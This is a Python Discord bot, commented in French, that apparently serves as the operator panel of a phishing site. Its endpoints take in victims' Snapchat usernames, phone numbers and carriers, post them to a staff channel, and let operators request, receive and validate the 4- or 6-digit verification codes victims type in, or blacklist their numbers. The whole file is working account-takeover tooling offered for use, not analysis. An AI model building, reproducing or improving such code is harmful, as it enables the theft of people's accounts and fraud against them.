import os
import time
import asyncio
import requests
import discord
from discord.ext import commands
from aiohttp import web as aweb
from dotenv import load_dotenv
import database as D

load_dotenv()
D.init_db()

TOKEN = os.getenv("ADMIN_BOT_TOKEN")
GUILD = int(os.getenv("ADMIN_GUILD_ID", "0"))
SALON_NUMS = int(os.getenv("SALON_NUMS", "0"))
SALON_LOGS = int(os.getenv("SALON_LOGS", "0"))
WEB = f"http://127.0.0.1:{os.environ.get('PORT', '5000')}"
INTERNAL_SECRET = os.getenv("INTERNAL_SECRET", "")
PUBLIC_URL = os.getenv("PUBLIC_URL", "http://localhost:8080").rstrip("/")

COLOR_GOLD = 0xFFE600
COLOR_GREEN = 0x4ADE80
COLOR_RED = 0xFF3B3B
COLOR_BLUE = 0x5865F2
COLOR_GRAY = 0x2B2D31

intents = discord.Intents.default()
intents.message_content = True
intents.members = True
bot = commands.Bot(command_prefix="!", intents=intents)


def get_sid_from_embed(emb):
    if not emb: return None
    f = (emb.footer.text or "") if emb.footer else ""
    if "sid:" in f:
        return f.split("sid:")[-1].strip().split()[0]
    return None


def get_sid_from_message(msg):
    if not msg.embeds: return None
    return get_sid_from_embed(msg.embeds[0])


async def notify_web(sid: str, state: str) -> bool:
    headers = {}
    if INTERNAL_SECRET: headers["X-Internal-Secret"] = INTERNAL_SECRET
    def _do_request():
        try:
            r = requests.post(f"{WEB}/internal/set_state", json={"sid": sid, "state": state}, headers=headers, timeout=5)
            return r.status_code == 200
        except: return False
    return await asyncio.to_thread(_do_request)


def _notif_embed(ok: bool, message: str) -> discord.Embed:
    if ok: return discord.Embed(title="✅ Succès", description=message, color=COLOR_GREEN)
    return discord.Embed(title="❌ Erreur", description="Impossible de contacter le site.", color=COLOR_RED)


class ViewDM2(discord.ui.View):
    def __init__(self):
        super().__init__(timeout=None)

    async def _act(self, itx, state: str, message: str):
        await itx.response.defer(ephemeral=True)
        sid = get_sid_from_message(itx.message)
        if not sid:
            return await itx.followup.send("❌ Impossible de retrouver la session.", ephemeral=True)
        ok = await notify_web(sid, state)
        if ok:
            emb = itx.message.embeds[0]
            if state == "code_ok":
                emb.color = COLOR_GREEN
                emb.description = f"✅ Code validé par {itx.user.mention} !"
            elif state == "need_again":
                emb.color = COLOR_RED
                emb.description = f"❌ Code refusé par {itx.user.mention}."
            elif state == "banned":
                emb.color = COLOR_RED
                emb.description = f"⛔ Blacklisté par {itx.user.mention}."
            await itx.message.edit(embed=emb, view=None)
        await itx.followup.send(embed=_notif_embed(ok, message if ok else ""), ephemeral=True)

    @discord.ui.button(label="✅ Code OK", style=discord.ButtonStyle.success, custom_id="code_ok_btn")
    async def code_ok(self, itx, btn): await self._act(itx, "code_ok", "L'utilisateur a été validé.")
    @discord.ui.button(label="❌ Code KO", style=discord.ButtonStyle.danger, custom_id="code_ko_btn")
    async def code_ko(self, itx, btn): await self._act(itx, "need_again", "L'utilisateur doit réessayer.")
    @discord.ui.button(label="⛔ Blacklist", style=discord.ButtonStyle.danger, custom_id="blacklist_btn")
    async def bl(self, itx, btn):
        sid = get_sid_from_message(itx.message)
        s = D.get_session(sid) if sid else None
        if s and s.get("phone"):
            D.add_blacklist("phone", s["phone"])
        await self._act(itx, "banned", "Le numéro a été banni.")


class ViewDM1(discord.ui.View):
    def __init__(self):
        super().__init__(timeout=None)

    async def _act(self, itx, state: str, message: str):
        await itx.response.defer(ephemeral=True)
        sid = get_sid_from_message(itx.message)
        if not sid:
            return await itx.followup.send("❌ Impossible de retrouver la session.", ephemeral=True)
        ok = await notify_web(sid, state)
        if ok:
            emb = itx.message.embeds[0]
            emb.color = COLOR_GRAY
            emb.description = f"Pris en charge par {itx.user.mention}.\n⏳ **En attente du code de la part du client...**"
            await itx.message.edit(embed=emb, view=None)
        await itx.followup.send(embed=_notif_embed(ok, message if ok else ""), ephemeral=True)

    @discord.ui.button(label="Code 4 chiffres", style=discord.ButtonStyle.primary, custom_id="code4_btn")
    async def c4(self, itx, btn): await self._act(itx, "need4", "Attente d'un code à 4 chiffres.")
    @discord.ui.button(label="Code 6 chiffres", style=discord.ButtonStyle.primary, custom_id="code6_btn")
    async def c6(self, itx, btn): await self._act(itx, "need6", "Attente d'un code à 6 chiffres.")
    @discord.ui.button(label="📵 Numéro incorrect", style=discord.ButtonStyle.secondary, custom_id="retry_phone_btn")
    async def bad(self, itx, btn): await self._act(itx, "retry_phone", "L'utilisateur doit re-saisir son numéro.")


class NumeroView(discord.ui.View):
    def __init__(self):
        super().__init__(timeout=None)

    @discord.ui.button(label="📥 Récupérer", style=discord.ButtonStyle.green, custom_id="take_numero_btn")
    async def take(self, itx, btn):
        # Si déjà pris (bouton déjà désactivé sur ce message)
        try:
            comp = itx.message.components[0].children[0]
            if comp.disabled:
                return await itx.response.send_message("Déjà récupéré.", ephemeral=True)
        except Exception:
            pass

        sid = get_sid_from_message(itx.message)
        if not sid:
            return await itx.response.send_message("❌ Session introuvable.", ephemeral=True)

        sess = D.get_session(sid)
        if not sess:
            return await itx.response.send_message("❌ Session introuvable en base.", ephemeral=True)

        # On récupère le numéro complet dans le champ Téléphone de l'embed
        emb = itx.message.embeds[0]
        phone = sess.get("phone", "")
        snap = sess.get("snap", "")
        for field in emb.fields:
            if "Pseudo" in field.name:
                snap = field.value.replace("`", "").strip()
            if "Téléphone" in field.name:
                phone = field.value.replace("`", "").strip()

        # On marque le message comme pris
        emb.color = COLOR_BLUE
        emb.description = f"Pris en charge par {itx.user.mention}.\nChoisissez la longueur du code à demander :"
        await itx.response.edit_message(embed=emb, view=ViewDM1())


async def new_numero(request):
    data = await request.json()
    slug = data.get("site_slug") or ""
    sid = data["sid"]
    ch = None
    if slug:
        site = D.get_site(slug)
        if site:
            ch = bot.get_channel(site["channel_id"])
    if not ch:
        ch = bot.get_channel(SALON_NUMS)
    if ch:
        # On enregistre le salon dans la session pour retrouver après redéploiement
        D.update_session(sid, channel_id=ch.id)
        emb = discord.Embed(title="📥 Nouveau numéro", color=COLOR_GOLD)
        emb.add_field(name="👤 Pseudo Snap", value=f"`{data['snap']}`", inline=True)
        emb.add_field(name="📞 Téléphone", value=f"`{data['phone']}`", inline=True)
        emb.add_field(name="📡 Opérateur", value=f"`{data.get('operator', 'inconnu').capitalize()}`", inline=True)
        footer = f"sid:{sid}"
        if slug:
            footer += f" • Site : /u/{slug}"
        emb.set_footer(text=footer)
        await ch.send(content="<@&1582435208026660884> 🔔 Nouveau numéro !", embed=emb, view=NumeroView())
    else:
        print(f"[bot_admin] ERREUR : aucun salon trouvé pour slug={slug}")
    return aweb.json_response({"ok": True, "state": "sent"})


async def code_recu(request):
    data = await request.json()
    sid = data.get("sid")
    code = str(data.get("code", ""))
    sess = D.get_session(sid)
    if sess:
        ch_id = sess.get("channel_id")
        ch = bot.get_channel(ch_id) if ch_id else None
        if not ch:
            ch = bot.get_channel(SALON_NUMS)
        if ch:
            emb = discord.Embed(title="🔑 Code reçu", description=f"Code pour **{sess.get('snap', '')}**", color=COLOR_BLUE)
            emb.add_field(name="Code", value=f"## `{code}`", inline=False)
            emb.add_field(name="📞 Téléphone", value=f"`{sess.get('phone', '')}`", inline=True)
            emb.set_footer(text=f"sid:{sid}")
            try:
                await ch.send(embed=emb, view=ViewDM2())
            except Exception as e:
                print("Erreur envoi code :", e)
    return aweb.json_response({"ok": True, "state": "code_sent"})


async def start_http():
    app = aweb.Application()
    app.router.add_post("/new_numero", new_numero)
    app.router.add_post("/code_recu", code_recu)
    runner = aweb.AppRunner(app)
    await runner.setup()
    site = aweb.TCPSite(runner, "127.0.0.1", 5100)
    await site.start()
    print("[bot_admin] Serveur HTTP interne démarré sur le port 5100.")


@bot.event
async def on_ready():
    print(f"[bot_admin] Connecté en tant que {bot.user}")
    await bot.tree.sync(guild=discord.Object(GUILD))
    asyncio.create_task(start_http())

    # Ré-enregistre les vues persistantes pour que les anciens panneaux/boutons marchent après redéploiement
    bot.add_view(NumeroView())
    bot.add_view(ViewDM1())
    bot.add_view(ViewDM2())

    ch = bot.get_channel(SALON_NUMS)
    if ch:
        print(f"[bot_admin] Vérification OK : le salon '{ch.name}' a été trouvé.")
    else:
        print(f"[bot_admin] ATTENTION : Impossible de trouver le salon avec l'ID {SALON_NUMS}.")
